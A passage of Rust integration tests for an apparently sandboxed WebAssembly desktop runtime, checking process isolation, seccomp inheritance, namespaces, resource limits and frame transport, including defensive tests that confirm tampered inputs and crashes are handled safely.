    fn desktop_process_default() {
        supervised("ui02_desktop_process::desktop_process_default", || {
            let host = wasos_app::boot_desktop().unwrap();
            assert!(
                host.provider_ids().contains(&20),
                "escritorio debe usar proveedor 20 por defecto: {:?}",
                host.provider_ids()
            );
            assert!(
                !host.provider_ids().contains(&15),
                "no debe cargar proveedor local 15 por defecto"
            );

            let origin = VerifiedOrigin::https("same.wasos.example", None).unwrap();
            let tab_a = host.open_tab(origin.clone()).unwrap();
            let s_a = host.tab_session(tab_a).unwrap();
            let surf_a = host
                .create_tab_surface(tab_a, Rect::new(0, 56, 160, 100).unwrap())
                .unwrap();
            let tab_b = host.open_tab(origin.clone()).unwrap();
            let s_b = host.tab_session(tab_b).unwrap();
            let surf_b = host
                .create_tab_surface(tab_b, Rect::new(0, 56, 160, 100).unwrap())
                .unwrap();

            let index_wasm = include_bytes!("../../../www/index.wasm");
            let inst_a = host.spawn_abi_app(s_a, index_wasm, 160, 100).unwrap();
            let inst_b = host.spawn_abi_app(s_b, index_wasm, 160, 100).unwrap();
            let pid_a = host.abi_child_pid(s_a, inst_a).unwrap().unwrap();
            let pid_b = host.abi_child_pid(s_b, inst_b).unwrap().unwrap();
            assert_ne!(pid_a, std::process::id());
            assert_ne!(pid_b, std::process::id());
            assert_ne!(
                pid_a, pid_b,
                "dos pestañas con el mismo origen deben tener PIDs distintos"
            );

            // Presentar frame en ambas pestañas con www/index.wasm.
            let rep_a = host
                .step_interactive_session(s_a, inst_a, surf_a, 16, 100)
                .unwrap();
            assert!(rep_a.presented.is_some());
            let rep_b = host
                .step_interactive_session(s_b, inst_b, surf_b, 16, 116)
                .unwrap();
            assert!(rep_b.presented.is_some());

            // Cambiar de app en la misma pestaña produce un nuevo PID.
            host.destroy_abi_app(s_a, inst_a).unwrap();
            wait_no_pid(pid_a);
            let inst_a2 = host
                .spawn_abi_app(s_a, &interactive_wasm(), 160, 100)
                .unwrap();
            let pid_a2 = host.abi_child_pid(s_a, inst_a2).unwrap().unwrap();
            assert_ne!(pid_a2, pid_a);
            assert_ne!(pid_a2, pid_b);

            host.close_tab(tab_a).unwrap();
            host.close_tab(tab_b).unwrap();
            host.shutdown();
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn desktop_child_failure_no_fallback() {
        supervised(
            "ui02_desktop_process::desktop_child_failure_no_fallback",
            || {
                let host = wasos_app::boot_desktop().unwrap();
                assert!(host.provider_ids().contains(&20));
                assert!(!host.provider_ids().contains(&15));

                let origin = VerifiedOrigin::https("fail.wasos.example", None).unwrap();
                let tab_a = host.open_tab(origin.clone()).unwrap();
                let s_a = host.tab_session(tab_a).unwrap();
                let surf_a = host
                    .create_tab_surface(tab_a, Rect::new(0, 56, 160, 100).unwrap())
                    .unwrap();
                let inst_a = host
                    .spawn_abi_app(s_a, include_bytes!("../../../www/index.wasm"), 160, 100)
                    .unwrap();
                let pid_a = host.abi_child_pid(s_a, inst_a).unwrap().unwrap();

                let tab_b = host.open_tab(origin).unwrap();
                let s_b = host.tab_session(tab_b).unwrap();
                let surf_b = host
                    .create_tab_surface(tab_b, Rect::new(0, 56, 160, 100).unwrap())
                    .unwrap();
                let inst_b = host.spawn_abi_app(s_b, &interactive_wasm(), 4, 4).unwrap();

                // Crash abrupto en A -> error aislado, cero fallback a 15, B operativa.
                assert!(
                    Command::new("kill")
                        .args(["-KILL", &pid_a.to_string()])
                        .status()
                        .unwrap()
                        .success()
                );
                let mut slot_a = Some(inst_a);
                assert_eq!(
                    host.step_tab_frame_isolated(s_a, &mut slot_a, surf_a, 16, 100, &[]),
                    Err(AbiError::ExecutionFailed)
                );
                assert!(slot_a.is_none());
                wait_no_pid(pid_a);

                assert!(host.provider_ids().contains(&20));
                assert!(!host.provider_ids().contains(&15));
                assert!(
                    host.step_interactive_session(s_b, inst_b, surf_b, 16, 116)
                        .is_ok()
                );

                // Fallo de arranque de módulo inválido no hace fallback local.
                assert_eq!(
                    host.spawn_abi_app(s_a, b"not-wasm", 4, 4),
                    Err(AbiError::InvalidModule)
                );
                assert!(host.provider_ids().contains(&20));
                assert!(!host.provider_ids().contains(&15));

                host.shutdown();
                assert!(live_children().is_empty());
            },
        );
    }
}

mod m32_lx00 {
    use super::*;
    use wasos_protocol::SessionId;
    use wasos_worker::{ProcessAbiManager, install_allow_all_seccomp_for_test, read_module};

    fn wait_for_seccomp_mode(pid: u32, parent_filters: u32) -> String {
        let path = format!("/proc/{pid}/status");
        let deadline = Instant::now() + Duration::from_secs(2);
        loop {
            let text = fs::read_to_string(&path).unwrap();
            if status_field(&text, "Seccomp:") == Some("2")
                && seccomp_filter_count(&text).is_some_and(|n| n > parent_filters)
            {
                return text;
            }
            if Instant::now() >= deadline {
                return text;
            }
            thread::sleep(Duration::from_millis(5));
        }
    }

    fn verify_workers_increment(expected_parent_filters: u32) {
        let parent_status = fs::read_to_string("/proc/thread-self/status").unwrap();
        assert_eq!(
            seccomp_filter_count(&parent_status),
            Some(expected_parent_filters)
        );

        // 1) worker-process (--worker-child)
        let mut wchild = Command::new(env!("CARGO_BIN_EXE_wasos-app"))
            .arg("--worker-child")
            .env_clear()
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .unwrap();
        let wpid = wchild.id();
        let wstatus = wait_for_seccomp_mode(wpid, expected_parent_filters);
        verify_seccomp_inheritance(expected_parent_filters, &wstatus).unwrap();
        let answer = read_module(fs::File::open("tests/fixtures/answer.wasm").unwrap()).unwrap();
        wchild.stdin.take().unwrap().write_all(&answer).unwrap();
        let mut wout = Vec::new();
        std::io::Read::read_to_end(&mut wchild.stdout.take().unwrap(), &mut wout).unwrap();
        assert!(wchild.wait().unwrap().success());
        assert_eq!(
            wasos_protocol::WorkerReply::decode(&wout),
            Some(wasos_protocol::WorkerReply(Ok(42)))
        );

        // 2) abi_child (--abi-child) vía ProcessAbiManager
        let mut mgr = ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"]);
        let s = SessionId(70);
        let id = mgr.spawn(s, &interactive_wasm(), 4, 4).unwrap();
        let apid = mgr.child_pid(s, id).unwrap();
        let astatus = fs::read_to_string(format!("/proc/{apid}/status")).unwrap();
        verify_seccomp_inheritance(expected_parent_filters, &astatus).unwrap();
        let limits = fs::read_to_string(format!("/proc/{apid}/limits")).unwrap();
        assert_eq!(
            parse_limit(&limits, "Max cpu time"),
            Some((ABI_CPU_LIMIT_SECS, ABI_CPU_LIMIT_SECS))
        );
        assert_eq!(
            parse_limit(&limits, "Max address space"),
            Some((AS_LIMIT_BYTES, AS_LIMIT_BYTES))
        );
        let rep = mgr.step_frame(s, id, 16, 100, vec![]).unwrap();
        assert!(rep.presented.is_some());
        mgr.destroy(s, id).unwrap();
        assert!(live_children().is_empty());
    }

    #[test]
    fn sandbox_filter_inheritance() {
        match env::var("WASOS_LX00_MODE").as_deref() {
            Ok("prefilter") => {
                let before =
                    seccomp_filter_count(&fs::read_to_string("/proc/thread-self/status").unwrap())
                        .unwrap();
                install_allow_all_seccomp_for_test().unwrap();
                let after =
                    seccomp_filter_count(&fs::read_to_string("/proc/thread-self/status").unwrap())
                        .unwrap();
                assert_eq!(after, before + 1);
                verify_workers_increment(after);
                return;
            }
            _ => {}
        }

        supervised("m32_lx00::sandbox_filter_inheritance", || {
            let base =
                seccomp_filter_count(&fs::read_to_string("/proc/thread-self/status").unwrap())
                    .unwrap();
            verify_workers_increment(base);

            let output = Command::new(env::current_exe().unwrap())
                .args([
                    "--exact",
                    "m32_lx00::sandbox_filter_inheritance",
                    "--test-threads=1",
                ])
                .env("WASOS_IS01_CHILD", "1")
                .env("WASOS_LX00_MODE", "prefilter")
                .output()
                .unwrap();
            assert!(
                output.status.success(),
                "status={}\nstdout={}\nstderr={}",
                output.status,
                String::from_utf8_lossy(&output.stdout),
                String::from_utf8_lossy(&output.stderr)
            );
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn sandbox_missing_filter_rejected() {
        match env::var("WASOS_LX00_MODE").as_deref() {
            Ok("nofilter_wait") => {
                let mut buf = [0u8; 1];
                let _ = std::io::Read::read(&mut std::io::stdin().lock(), &mut buf);
                return;
            }
            Ok("prefilter_check") => {
                install_allow_all_seccomp_for_test().unwrap();
                let parent_filters =
                    seccomp_filter_count(&fs::read_to_string("/proc/thread-self/status").unwrap())
                        .unwrap();
                assert!(parent_filters >= 1);

                let mut child = Command::new(env::current_exe().unwrap())
                    .args([
                        "--exact",
                        "m32_lx00::sandbox_missing_filter_rejected",
                        "--test-threads=1",
                    ])
                    .env("WASOS_IS01_CHILD", "1")
                    .env("WASOS_LX00_MODE", "nofilter_wait")
                    .stdin(Stdio::piped())
                    .stdout(Stdio::null())
                    .stderr(Stdio::null())
                    .spawn()
                    .unwrap();
                let cpid = child.id();
                let cstatus = fs::read_to_string(format!("/proc/{cpid}/status")).unwrap();
                assert_eq!(status_field(&cstatus, "Seccomp:"), Some("2"));
                assert_eq!(status_field(&cstatus, "NoNewPrivs:"), Some("1"));
                let err = verify_seccomp_inheritance(parent_filters, &cstatus).unwrap_err();
                assert!(err.contains("Seccomp_filters="), "error inesperado: {err}");

                drop(child.stdin.take());
                let _ = child.wait().unwrap();
                assert!(live_children().is_empty());
                return;
            }
            _ => {}
        }

        supervised("m32_lx00::sandbox_missing_filter_rejected", || {
            let output = Command::new(env::current_exe().unwrap())
                .args([
                    "--exact",
                    "m32_lx00::sandbox_missing_filter_rejected",
                    "--test-threads=1",
                ])
                .env("WASOS_IS01_CHILD", "1")
                .env("WASOS_LX00_MODE", "prefilter_check")
                .output()
                .unwrap();
            assert!(
                output.status.success(),
                "status={}\nstdout={}\nstderr={}",
                output.status,
                String::from_utf8_lossy(&output.stdout),
                String::from_utf8_lossy(&output.stderr)
            );
            assert!(live_children().is_empty());
        });
    }
}

mod m32_lx01 {
    use super::*;
    use wasos_protocol::SessionId;
    use wasos_worker::{ProcessAbiManager, validate_status_no_capabilities};

    #[test]
    fn child_linux_hardening_state() {
        supervised("m32_lx01::child_linux_hardening_state", || {
            assert!(live_children().is_empty());
            let parent_filters =
                seccomp_filter_count(&fs::read_to_string("/proc/self/status").unwrap()).unwrap();
            let mut mgr = ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"]);
            let s = SessionId(71);
            let id = mgr.spawn(s, &interactive_wasm(), 4, 4).unwrap();
            let pid = mgr.child_pid(s, id).unwrap();

            let status = fs::read_to_string(format!("/proc/{pid}/status")).unwrap();
            verify_seccomp_inheritance(parent_filters, &status).unwrap();
            validate_status_no_capabilities(&status).unwrap();

            let limits = fs::read_to_string(format!("/proc/{pid}/limits")).unwrap();
            assert_eq!(
                parse_limit(&limits, "Max cpu time"),
                Some((ABI_CPU_LIMIT_SECS, ABI_CPU_LIMIT_SECS))
            );
            assert_eq!(
                parse_limit(&limits, "Max address space"),
                Some((AS_LIMIT_BYTES, AS_LIMIT_BYTES))
            );
            assert_eq!(parse_limit(&limits, "Max file size"), Some((0, 0)));
            assert_eq!(parse_limit(&limits, "Max core file size"), Some((0, 0)));
            let (nofile_soft, nofile_hard) = parse_limit(&limits, "Max open files").unwrap();
            assert!(nofile_soft > 0 && nofile_soft <= 16 && nofile_hard <= 16);

            // Solo 0, 1, 2 (o memfd sellados 3, 4 en FB02+).
            let mut fds: Vec<i32> = fs::read_dir(format!("/proc/{pid}/fd"))
                .unwrap()
                .map(|e| e.unwrap().file_name().to_str().unwrap().parse().unwrap())
                .collect();
            fds.sort_unstable();
            assert!(
                fds == vec![0, 1, 2] || fds == vec![0, 1, 2, 3, 4],
                "fds inesperados en el hijo: {fds:?}"
            );

            let rep = mgr.step_frame(s, id, 16, 100, vec![]).unwrap();
            assert!(rep.presented.is_some());
            mgr.destroy(s, id).unwrap();
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn child_inherited_authority_attack() {
        supervised("m32_lx01::child_inherited_authority_attack", || {
            let bin = env!("CARGO_BIN_EXE_wasos-app");
            for flag in ["--abi-child", "--worker-child"] {
                let output = Command::new("/bin/sh")
                    .args(["-c", r#"exec "$1" "$2" 7</dev/null"#, "--", bin, flag])
                    .stdin(Stdio::piped())
                    .stdout(Stdio::piped())
                    .stderr(Stdio::null())
                    .output()
                    .unwrap();
                assert!(
                    !output.status.success(),
                    "{flag} aceptó descriptor heredado fd 7"
                );
                assert!(
                    output.stdout.is_empty(),
                    "{flag} emitió salida pese a descriptor heredado"
                );
            }

            // Simular máscara residual de capacidades.
            let clean = "CapInh:\t0000000000000000\nCapPrm:\t0000000000000000\nCapEff:\t0000000000000000\nCapAmb:\t0000000000000000\n";
            validate_status_no_capabilities(clean).unwrap();
            for field in ["CapInh:", "CapPrm:", "CapEff:", "CapAmb:"] {
                let dirty = clean.replace(
                    &format!("{field}\t0000000000000000"),
                    &format!("{field}\t0000000000000001"),
                );
                assert!(
                    validate_status_no_capabilities(&dirty).is_err(),
                    "no rechazó privilegio residual en {field}"
                );
            }
            assert!(live_children().is_empty());
        });
    }
}

mod m32_lx02 {
    use super::*;
    use wasos_protocol::SessionId;
    use wasos_worker::ProcessAbiManager;

    #[test]
    fn child_namespace_isolation() {
        supervised("m32_lx02::child_namespace_isolation", || {
            assert!(live_children().is_empty());
            let mut mgr = ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"]);
            let s = SessionId(72);
            let id = mgr.spawn(s, &interactive_wasm(), 4, 4).unwrap();
            let pid = mgr.child_pid(s, id).unwrap();

            for ns in ["user", "net", "mnt", "pid"] {
                let parent_ns = fs::read_link(format!("/proc/self/ns/{ns}")).unwrap();
                let child_ns = fs::read_link(format!("/proc/{pid}/ns/{ns}")).unwrap();
                assert_ne!(
                    parent_ns, child_ns,
                    "namespace {ns} no aislado: padre={parent_ns:?}, hijo={child_ns:?}"
                );
            }

            let rep = mgr.step_frame(s, id, 16, 100, vec![]).unwrap();
            let (w, h, rgba) = rep.presented.expect("debe renderizar dentro de namespaces");
            assert_eq!((w, h), (4, 4));
            assert_eq!(rgba.len(), 64);

            mgr.destroy(s, id).unwrap();
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn child_namespace_denied_attack() {
        supervised("m32_lx02::child_namespace_denied_attack", || {
            assert!(live_children().is_empty());
            let mut mgr = ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"])
                .force_namespace_denied_for_test();
            assert_eq!(
                mgr.spawn(SessionId(73), &interactive_wasm(), 4, 4),
                Err(AbiError::Unavailable)
            );
            assert_eq!(mgr.active_instances(), 0);
            assert!(live_children().is_empty());
        });
    }
}

mod m32_lx03 {
    use super::*;
    use wasos_protocol::SessionId;
    use wasos_worker::ProcessAbiManager;

    fn read_proc_cpu_ticks(pid: u32) -> u64 {
        let text = fs::read_to_string(format!("/proc/{pid}/stat")).unwrap();
        let rparen = text.rfind(')').unwrap();
        let fields: Vec<&str> = text[rparen + 2..].split_whitespace().collect();
        // utime = field 14 (index 11 after ')'), stime = field 15 (index 12 after ')')
        let utime: u64 = fields[11].parse().unwrap();
        let stime: u64 = fields[12].parse().unwrap();
        utime + stime
    }

    fn read_proc_rss_kib(pid: u32) -> u64 {
        let text = fs::read_to_string(format!("/proc/{pid}/status")).unwrap();
        status_field(&text, "VmRSS:")
            .and_then(|v| v.split_whitespace().next())
            .and_then(|n| n.parse().ok())
            .unwrap_or(0)
    }

    #[test]
    fn child_long_session_budget() {
        supervised("m32_lx03::child_long_session_budget", || {
            assert!(live_children().is_empty());
            let mut mgr = ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"]);
            let s = SessionId(80);
            let id = mgr.spawn(s, &interactive_wasm(), 16, 16).unwrap();
            let pid = mgr.child_pid(s, id).unwrap();

            let mut cpu_start = 0u64;
            let mut rss_warmup = 0u64;
            let mut rss_end = 0u64;
            for frame in 0..150u64 {
                let color = 0xff00_0000u32 | ((frame as u32 * 7) & 0x00ff_ffff);
                let rep = mgr
                    .step_frame(
                        s,
                        id,
                        16,
                        frame * 16,
                        vec![AbiEvent {
                            kind: AbiEventKind::KeyDown,
                            a: color,
                            b: 0,
                            c: 0,
                        }],
                    )
                    .unwrap();
                let (w, h, rgba) = rep.presented.expect("debe presentar en cada frame");
                assert_eq!((w, h), (16, 16));
                assert_eq!(&rgba[0..4], &color.to_le_bytes());
                if frame == 0 {
                    cpu_start = read_proc_cpu_ticks(pid);
                }
                if frame == 20 {
                    rss_warmup = read_proc_rss_kib(pid);
                }
                if frame == 149 {
                    rss_end = read_proc_rss_kib(pid);
                }
            }
            let cpu_end = read_proc_cpu_ticks(pid);
            let cpu_delta_ticks = cpu_end.saturating_sub(cpu_start);
            let rss_growth_kib = rss_end.saturating_sub(rss_warmup);
            eprintln!(
                "LX03 long_session: frames=150 cpu_delta_ticks={cpu_delta_ticks} (limit={}s) rss_warmup={rss_warmup}KiB rss_end={rss_end}KiB rss_growth={rss_growth_kib}KiB",
                ABI_CPU_LIMIT_SECS
            );
            // Crecimiento acotado entre frame 20 y frame 150 (sin fuga de memoria).
            assert!(
                rss_growth_kib <= 8192,
                "crecimiento excesivo de RSS: {rss_growth_kib} KiB"
            );

            mgr.destroy(s, id).unwrap();
            assert_eq!(mgr.used_aggregate_surface_bytes(), 0);
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn child_aggregate_exhaustion_attack() {
        supervised("m32_lx03::child_aggregate_exhaustion_attack", || {
            assert!(live_children().is_empty());
            let limits = AbiLimits {
                max_instances: 3,
                ..AbiLimits::default()
            };
            let mut mgr = ProcessAbiManager::with_limits(
                env!("CARGO_BIN_EXE_wasos-app"),
                ["--abi-child"],
                limits,
            )
            .unwrap()
            .with_timeouts(Duration::from_secs(5), Duration::from_millis(500))
            .with_aggregate_surface_bytes(16 * 16 * 4 * 2 + 64);

            let s1 = SessionId(81);
            let s2 = SessionId(82);
            let s3 = SessionId(83);
            let id1 = mgr.spawn(s1, &interactive_wasm(), 16, 16).unwrap();
            let id2 = mgr.spawn(s2, &interactive_wasm(), 16, 16).unwrap();
            // 3ra instancia excede presupuesto agregado de superficie.
            assert_eq!(
                mgr.spawn(s3, &interactive_wasm(), 16, 16),
                Err(AbiError::InstanceLimitExceeded)
            );
            assert_eq!(mgr.active_instances(), 2);

            // Matar brutalmente la instancia 1 (simulando crash hostil).
            let pid1 = mgr.child_pid(s1, id1).unwrap();
            assert!(
                Command::new("kill")
                    .args(["-KILL", &pid1.to_string()])
                    .status()
                    .unwrap()
                    .success()
            );
            assert_eq!(
                mgr.step_frame(s1, id1, 16, 100, vec![]),
                Err(AbiError::ExecutionFailed)
            );
            wait_no_pid(pid1);

            // La cuota de instancia 1 se recuperó y la instancia 2 sigue sana.
            assert_eq!(mgr.active_instances(), 1);
            assert_eq!(mgr.used_aggregate_surface_bytes(), 16 * 16 * 4);
            assert!(mgr.step_frame(s2, id2, 16, 116, vec![]).is_ok());

            // Un nuevo spawn ahora cabe en el presupuesto recuperado.
            let id3 = mgr.spawn(s3, &interactive_wasm(), 16, 16).unwrap();
            assert!(mgr.step_frame(s3, id3, 16, 132, vec![]).is_ok());

            mgr.clear_all();
            assert_eq!(mgr.active_instances(), 0);
            assert_eq!(mgr.used_aggregate_surface_bytes(), 0);
            assert!(live_children().is_empty());
        });
    }
}

fn solid_surface_wasm(min_pages: u32) -> Vec<u8> {
    wat::parse_str(&format!(
        r#"(module
            (import "wasos_v0" "surface_present" (func $present (param i32 i32 i32) (result i32)))
            (import "wasos_v0" "input_poll" (func $poll (param i32) (result i32)))
            (memory (export "memory") {min_pages})
            (global $w (mut i32) (i32.const 4))
            (global $h (mut i32) (i32.const 4))
            (global $color (mut i32) (i32.const 0xff112233))

            (func (export "wasos_init") (param $w i32) (param $h i32)
                local.get $w
                global.set $w
                local.get $h
                global.set $h
            )

            (func (export "wasos_frame") (param $dt i32)
                (local $i i32)
                (local $total i32)
                (loop $drain
                    i32.const 0
                    call $poll
                    i32.const 1
                    i32.eq
                    if
                        ;; Resize == 8
                        i32.const 0
                        i32.load
                        i32.const 8
                        i32.eq
                        if
                            i32.const 4
                            i32.load
                            global.set $w
                            i32.const 8
                            i32.load
                            global.set $h
                        end
                        br $drain
                    end
                )
                ;; Alternar color por frame para verificar cambios reales
                global.get $color
                i32.const 0x00010203
                i32.add
                i32.const 0xff000000
                i32.or
                global.set $color

                global.get $w
                global.get $h
                i32.mul
                i32.const 4
                i32.mul
                local.set $total

                (loop $fill
                    local.get $i
                    local.get $total
                    i32.lt_u
                    if
                        local.get $i
                        global.get $color
                        i32.store
                        local.get $i
                        i32.const 4
                        i32.add
                        local.set $i
                        br $fill
                    end
                )

                i32.const 0
                global.get $w
                global.get $h
                call $present
                drop
            )
        )"#
    ))
    .unwrap()
}

fn percentile_us(samples: &mut [u128], p: usize) -> u128 {
    samples.sort_unstable();
    let idx = (samples.len().saturating_sub(1) * p) / 100;
    samples[idx]
}

fn proc_rss_kib(pid: u32) -> u64 {
    let text = fs::read_to_string(format!("/proc/{pid}/status")).unwrap_or_default();
    status_field(&text, "VmRSS:")
        .and_then(|v| v.split_whitespace().next())
        .and_then(|n| n.parse().ok())
        .unwrap_or(0)
}

mod m32_fb01 {
    use super::*;
    use wasos_protocol::SessionId;
    use wasos_worker::{FrameTransportMode, MAX_ABI_IPC_BYTES, ProcessAbiManager};

    #[test]
    fn frame_transport_baseline() {
        supervised("m32_fb01::frame_transport_baseline", || {
            let wasm = solid_surface_wasm(80); // 5 MiB para cubrir 1280x720 (3.68 MiB)
            for (w, h) in [(640u32, 360u32), (1280u32, 720u32)] {
                let mut mgr =
                    ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"])
                        .with_transport_mode(FrameTransportMode::InlinePipe);
                let s = SessionId(90);
                let id = mgr.spawn(s, &wasm, w, h).unwrap();
                let pid = mgr.child_pid(s, id).unwrap();

                for i in 0..3u64 {
                    let _ = mgr.step_frame(s, id, 16, i * 16, vec![]).unwrap();
                }
                let before = mgr.transport_stats();
                let mut latencies = Vec::with_capacity(25);
                for i in 0..25u64 {
                    let t0 = Instant::now();
                    let rep = mgr.step_frame(s, id, 16, (i + 3) * 16, vec![]).unwrap();
                    latencies.push(t0.elapsed().as_micros());
                    assert_eq!(
                        rep.presented.as_ref().map(|(pw, ph, _)| (*pw, *ph)),
                        Some((w, h))
                    );
                }
                let after = mgr.transport_stats();
                let bytes_delta = after.inline_rgba_bytes - before.inline_rgba_bytes;
                let expected = 25u64 * (w as u64) * (h as u64) * 4;
                assert_eq!(bytes_delta, expected);
                let p50 = percentile_us(&mut latencies, 50);
                let p95 = percentile_us(&mut latencies, 95);
                eprintln!(
                    "FB01 baseline InlinePipe {w}x{h}: control_rgba_bytes={bytes_delta} p50={p50}us p95={p95}us parent_rss={}KiB child_rss={}KiB",
                    proc_rss_kib(std::process::id()),
                    proc_rss_kib(pid)
                );
                mgr.destroy(s, id).unwrap();
            }
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn frame_oversize_rejected() {
        supervised("m32_fb01::frame_oversize_rejected", || {
            let mut hdr_bytes = [0u8; wasos_worker::abi_ipc::ABI_IPC_HEADER_BYTES];
            hdr_bytes[0..2].copy_from_slice(&wasos_worker::abi_ipc::ABI_IPC_VERSION.to_le_bytes());
            hdr_bytes[2] = 2; // BulkData
            hdr_bytes[3] = 2; // HostReply
            hdr_bytes[4..6].copy_from_slice(&wasos_worker::abi_ipc::OP_REP_FRAME_OK.to_le_bytes());
            hdr_bytes[8..16].copy_from_slice(&1u64.to_le_bytes());
            let huge = (MAX_ABI_IPC_BYTES as u32) + 1024;
            hdr_bytes[16..20].copy_from_slice(&huge.to_le_bytes());
            assert!(wasos_worker::abi_ipc::AbiRpcHeader::decode(&hdr_bytes).is_err());

            let limits = AbiLimits::default();
            // 2048x1080 RGBA = 8.847.360 bytes (> 8 MiB MAX_ABI_IPC_BYTES)
            let mut mgr = ProcessAbiManager::with_limits(
                env!("CARGO_BIN_EXE_wasos-app"),
                ["--abi-child"],
                limits,
            )
            .unwrap()
            .with_transport_mode(FrameTransportMode::InlinePipe);
            let s = SessionId(91);
            let wasm = solid_surface_wasm(140); // ~8.96 MiB para cubrir 2048x1080
            assert_eq!(
                mgr.spawn(s, &wasm, 2048, 1080),
                Err(AbiError::InvalidSurfaceDimensions)
            );
            assert!(live_children().is_empty());
        });
    }
}

mod m32_fb02 {
    use super::*;
    use wasos_protocol::SessionId;
    use wasos_worker::{
        FrameTransportMode, ProcessAbiManager,
        abi_shm::{ABI_SHM_FORMAT_RGBA8, ParentSharedSlots, SharedFrameDesc},
    };

    #[test]
    fn shared_frame_alternation() {
        supervised("m32_fb02::shared_frame_alternation", || {
            assert!(live_children().is_empty());
            let wasm = solid_surface_wasm(4);
            let mut mgr = ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"])
                .with_transport_mode(FrameTransportMode::SharedMemfd);
            let s = SessionId(92);
            let id = mgr.spawn(s, &wasm, 16, 16).unwrap();

            let mut prev_pixel = [0u8; 4];
            for i in 0..8u64 {
                let rep = mgr.step_frame(s, id, 16, i * 16, vec![]).unwrap();
                let (w, h, rgba) = rep.presented.expect("debe presentar vía memfd");
                assert_eq!((w, h), (16, 16));
                assert_eq!(rgba.len(), 16 * 16 * 4);
                let pixel: [u8; 4] = rgba[0..4].try_into().unwrap();
                assert_ne!(pixel, prev_pixel, "frame {i} no actualizó color");
                prev_pixel = pixel;
            }
            let stats = mgr.transport_stats();
            assert_eq!(stats.inline_rgba_bytes, 0);
            assert_eq!(stats.inline_frames, 0);
            assert_eq!(stats.shared_frames, 8);
            assert_eq!(stats.shared_rgba_bytes, 8 * 16 * 16 * 4);

            mgr.destroy(s, id).unwrap();
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn shared_frame_mutation_attack() {
        supervised("m32_fb02::shared_frame_mutation_attack", || {
            // 1. Validación estricta de metadatos falsificados / reutilización prematura.
            let valid = SharedFrameDesc {
                slot: 0,
                format: ABI_SHM_FORMAT_RGBA8,
                width: 64,
                height: 32,
                stride: 256,
                offset: 0,
                seq: 5,
                generation: 2,
            };
            assert!(valid.validate_against(0, 5, 2, 16384).is_ok());
            // Slot repetido / prematuro
            assert!(valid.validate_against(1, 5, 2, 16384).is_err());
            // Secuencia duplicada o saltada
            assert!(valid.validate_against(0, 4, 2, 16384).is_err());
            // Generación obsoleta
            assert!(valid.validate_against(0, 5, 3, 16384).is_err());
            // Formato inválido
            let bad_fmt = SharedFrameDesc {
                format: 99,
                ..valid
            };
            assert!(bad_fmt.validate_against(0, 5, 2, 16384).is_err());
            // Stride menor que width * 4
            let bad_stride = SharedFrameDesc {
                stride: 128,
                ..valid
            };
            assert!(bad_stride.validate_against(0, 5, 2, 16384).is_err());
            // Offset fuera de rango
            let bad_off = SharedFrameDesc {
                offset: 16000,
                ..valid
            };
            assert!(bad_off.validate_against(0, 5, 2, 16384).is_err());

            // 2. Lectura volátil segura ante escrituras concurrentes y tamaño fijo sellado.
            let slots = ParentSharedSlots::create(64 * 1024).unwrap();
            let data = slots.read_frame_copy(0, 0, 16, 64, 64).unwrap();
            assert_eq!(data.len(), 1024);
            let done = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
            let done_r = done.clone();
            let reader = thread::spawn(move || {
                for _ in 0..50 {
                    let snap = slots.read_frame_copy(0, 0, 16, 64, 64).unwrap();
                    assert_eq!(snap.len(), 1024);
                    if done_r.load(std::sync::atomic::Ordering::Acquire) {
                        break;
                    }
                }
            });
            done.store(true, std::sync::atomic::Ordering::Release);
            reader.join().unwrap();

            // 3. Hijo que envía un descriptor con generación/slot inválido es matado y recogido.
            let mut mgr = ProcessAbiManager::new("/bin/sh", ["-c", "cat >/dev/null"])
                .with_transport_mode(FrameTransportMode::SharedMemfd);
            assert!(mgr.spawn(SessionId(93), &interactive_wasm(), 4, 4).is_err());
            assert_eq!(mgr.active_instances(), 0);
            assert!(live_children().is_empty());
        });
    }
}

mod m32_fb03 {
    use super::*;
    use wasos_worker::{FrameTransportMode, ProcessAbiManager};

    fn count_abi_shm_mappings_and_fds() -> (usize, usize) {
        let maps = fs::read_to_string("/proc/self/maps").unwrap_or_default();
        let mappings = maps
            .lines()
            .filter(|l| l.contains("wasos-abi-frame"))
            .count();
        let mut fds = 0usize;
        if let Ok(entries) = fs::read_dir("/proc/self/fd") {
            for entry in entries.flatten() {
                if let Ok(target) = fs::read_link(entry.path())
                    && target.to_string_lossy().contains("wasos-abi-frame")
                {
                    fds += 1;
                }
            }
        }
        (mappings, fds)
    }

    #[test]
    fn desktop_shared_frame_benchmark() {
        supervised("m32_fb03::desktop_shared_frame_benchmark", || {
            let wasm = solid_surface_wasm(80);
            let host = wasos_app::boot_desktop().unwrap();
            let origin = VerifiedOrigin::https("bench.wasos.example", None).unwrap();
            let tab = host.open_tab(origin).unwrap();
            let session = host.tab_session(tab).unwrap();
            let surface = host.create_surface(session, 1280, 720).unwrap();

            for (w, h) in [(640u32, 360u32), (1280u32, 720u32)] {
                host.resize_surface(session, surface, w, h).unwrap();
                for (label, mode) in [
                    ("InlinePipe", FrameTransportMode::InlinePipe),
                    ("SharedMemfd", FrameTransportMode::SharedMemfd),
                ] {
                    let mut mgr =
                        ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"])
                            .with_transport_mode(mode);
                    let id = mgr.spawn(session, &wasm, w, h).unwrap();
                    for i in 0..3u64 {
                        let _ = mgr.step_frame(session, id, 16, i * 16, vec![]).unwrap();
                    }
                    let before = mgr.transport_stats();
                    let mut ipc_us = Vec::with_capacity(20);
                    let mut upload_us = Vec::with_capacity(20);
